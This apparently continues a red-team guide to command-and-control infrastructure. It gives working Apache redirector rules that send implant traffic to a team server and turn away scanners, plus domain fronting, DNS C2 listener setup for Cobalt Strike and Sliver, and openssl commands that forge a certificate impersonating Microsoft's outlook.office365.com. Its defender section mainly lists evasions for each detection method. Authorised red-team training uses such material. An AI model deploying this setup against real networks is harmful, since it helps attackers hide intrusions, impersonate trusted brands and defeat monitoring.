# offensive-c2-frameworks (continued - part 2)

```apache
# /etc/apache2/sites-enabled/redirector.conf
# Redirect valid C2 traffic to team server, send everything else to a decoy

<VirtualHost *:443>
    ServerName cdn-static.example.com
    SSLEngine on
    SSLCertificateFile /etc/letsencrypt/live/cdn-static.example.com/fullchain.pem
    SSLCertificateKeyFile /etc/letsencrypt/live/cdn-static.example.com/privkey.pem

    RewriteEngine On

    # Block common scanners and researchers
    RewriteCond %{HTTP_USER_AGENT} (curl|wget|python|scanner|nikto|nmap) [NC]
    RewriteRule ^.*$ https://www.microsoft.com/ [L,R=302]

    # Require correct URI paths matching your C2 profile
    RewriteCond %{REQUEST_URI} ^/owa/auth/logon\.aspx$ [OR]
    RewriteCond %{REQUEST_URI} ^/owa/service\.svc$ [OR]
    RewriteCond %{REQUEST_URI} ^/autodiscover/autodiscover\.xml$
    RewriteRule ^.*$ https://teamserver.internal:443%{REQUEST_URI} [P,L]

    # Everything else goes to a legitimate-looking decoy
    RewriteRule ^.*$ https://www.microsoft.com/ [L,R=302]

    ProxyPassReverse / https://teamserver.internal:443/
</VirtualHost>
```

### CDN Fronting and Domain Borrowing

```text
# Domain fronting: use a CDN where the Host header routes to your backend
# The outer TLS SNI shows a legitimate domain; the inner Host header reaches your C2

# Example with a CDN:
# 1. Register your backend with the CDN (e.g., cdn-12345.example-cdn.net)
# 2. In your C2 profile, set Host header to your CDN endpoint
# 3. Implants connect to a high-reputation CDN IP
# 4. Network monitors see traffic to the CDN, not your server

# Malleable profile snippet for CDN fronting
http-get {
    set uri "/content/static/js/app.js";
    client {
        header "Host" "your-tenant.cdn-provider.net";
        header "Accept" "*/*";
    }
}

# Domain borrowing: use an abandoned or unmonitored subdomain
# on a trusted domain that points to infrastructure you control
# Requires finding dangling CNAME or A records
```

---

## DNS-Based C2

DNS C2 operates over port 53 and often bypasses firewall restrictions. The tradeoff is bandwidth -- DNS channels are slow but resilient.

```bash
# DNS C2 infrastructure setup
# 1. Register a domain: c2ops.example.com
# 2. Create NS records pointing a subdomain to your team server
#    dns.c2ops.example.com  NS  ns1.c2ops.example.com
#    ns1.c2ops.example.com  A   <team-server-ip>

# 3. Configure Cobalt Strike DNS listener
#    Listeners > Add > Beacon DNS
#    DNS Hosts: dns.c2ops.example.com
#    DNS Port (Bind): 53

# 4. Sliver DNS listener
# sliver > dns --domains dns.c2ops.example.com --lport 53

# Verify DNS resolution reaches your server
dig A test.dns.c2ops.example.com @8.8.8.8
# If your team server receives the query, DNS C2 will function

# DNS over HTTPS (DoH) for the implant's DNS resolution
# prevents local DNS logging while maintaining DNS-based C2 transport
```

---

## Certificate Management

TLS certificates on your C2 infrastructure affect both OPSEC and implant trust validation.

```bash
# Let's Encrypt for legitimate-looking certificates
certbot certonly --standalone -d cdn-static.example.com \
    --agree-tos --email ops@example.com

# Self-signed with matching metadata for internal redirectors
openssl req -x509 -newkey rsa:4096 -sha256 -days 365 \
    -keyout c2.key -out c2.crt -nodes \
    -subj "/C=US/ST=Washington/L=Redmond/O=Microsoft Corporation/CN=outlook.office365.com" \
    -addext "subjectAltName=DNS:outlook.office365.com,DNS:*.office365.com"

# PKCS12 bundle for Cobalt Strike
openssl pkcs12 -export -in c2.crt -inkey c2.key -out c2.p12 \
    -name "outlook.office365.com" -passout pass:changeit

# Import into Cobalt Strike keystore
keytool -importkeystore -srckeystore c2.p12 -srcstoretype PKCS12 \
    -destkeystore c2.store -deststoretype JKS \
    -srcstorepass changeit -deststorepass changeit

# Certificate pinning in implants prevents MitM from security appliances
# Cobalt Strike: set trust_x509_c2 in malleable profile
# Sliver: mTLS provides mutual authentication by default
```

---

## Detection / Defender View

Network defenders and threat hunters target C2 at multiple layers:

- **JA3/JA3S fingerprinting**: TLS client and server hello fingerprints can identify C2 frameworks. Cobalt Strike's default Java TLS stack has distinctive JA3 hashes. Mitigation: use a custom TLS stack or CDN fronting to inherit the CDN's JA3S.
- **Beacon analysis**: Regular callback intervals, even with jitter, produce statistical patterns. Network detection tools (Rita, Zeek) perform frequency analysis on connection metadata. Mitigation: high jitter (40%+), variable sleep, interactive-only callbacks.
- **HTTP profile signatures**: Default malleable profiles have published signatures. Defenders extract indicators from profile configurations shared in threat intel. Mitigation: build custom profiles, avoid public templates, validate against known signature sets using c2lint.
- **DNS tunneling detection**: High query volumes to a single domain with high-entropy subdomain labels indicate DNS C2. Mitigation: rate-limit DNS callbacks, use short labels, mix with legitimate resolution.
- **Memory scanning**: EDR agents scan process memory for known C2 framework strings, reflective loader stubs, and shellcode patterns. Mitigation: sleep obfuscation, in-memory encryption, BOFs over fork-and-run.
- **Certificate anomalies**: Self-signed certificates, certificates with metadata mismatching the domain, or short-lived certificates raise alerts. Mitigation: use legitimate CA-issued certificates via Let's Encrypt.
- **Named pipe monitoring**: Sysmon EventID 17/18 logs named pipe creation and connection, revealing SMB Beacon pivoting. Mitigation: use pipe names that mimic legitimate Windows services.

---

## Engagement Cheatsheet

| Framework      | Primary Transport  | Stealth Feature           | Best Use Case                   | MITRE ID  |
|----------------|--------------------|---------------------------|---------------------------------|-----------|
| Cobalt Strike  | HTTPS/DNS/SMB      | Malleable profiles, BOFs  | Full-scope red team             | T1071.001 |
| Sliver         | mTLS/WireGuard/DNS | Multiplayer, armory       | Open-source alternative to CS   | T1573.002 |
| Mythic         | HTTP(S)            | Modular agents/profiles   | Custom agent requirements       | T1071.001 |
| Havoc          | HTTPS              | Ekko sleep, indirect syscalls | EDR-heavy environments       | T1573.001 |
| Metasploit     | HTTPS/TCP          | Extensive module library   | Initial access, CTF, lab work  | T1071.001 |

| Infrastructure    | Purpose                          | Key Configuration                    |
|-------------------|----------------------------------|--------------------------------------|
| Apache redirector | Filter C2 from scanners         | mod_rewrite rules matching profile   |
| CDN fronting      | Hide C2 behind trusted domains  | Host header routing to backend       |
| DNS C2            | Bypass firewall restrictions    | NS delegation to team server         |
| TLS certificates  | Avoid certificate-based alerts  | Let's Encrypt or metadata-matched    |

---

## Key References

- MITRE ATT&CK T1071 - Application Layer Protocol: https://attack.mitre.org/techniques/T1071/
- MITRE ATT&CK T1573 - Encrypted Channel: https://attack.mitre.org/techniques/T1573/
- MITRE ATT&CK T1090 - Proxy: https://attack.mitre.org/techniques/T1090/
- Cobalt Strike Documentation: https://hstechdocs.helpsystems.com/manuals/cobaltstrike/
- Sliver C2 Wiki: https://github.com/BishopFox/sliver/wiki
- Mythic Documentation: https://docs.mythic-c2.net/
- Havoc Framework: https://github.com/HavocFramework/Havoc
- Metasploit Framework: https://docs.metasploit.com/
- Red Team Infrastructure Wiki: https://github.com/bluscreenofjeff/Red-Team-Infrastructure-Wiki
- Malleable C2 Profile Collection: https://github.com/threatexpress/malleable-c2
- RITA (Real Intelligence Threat Analytics): https://github.com/activecm/rita
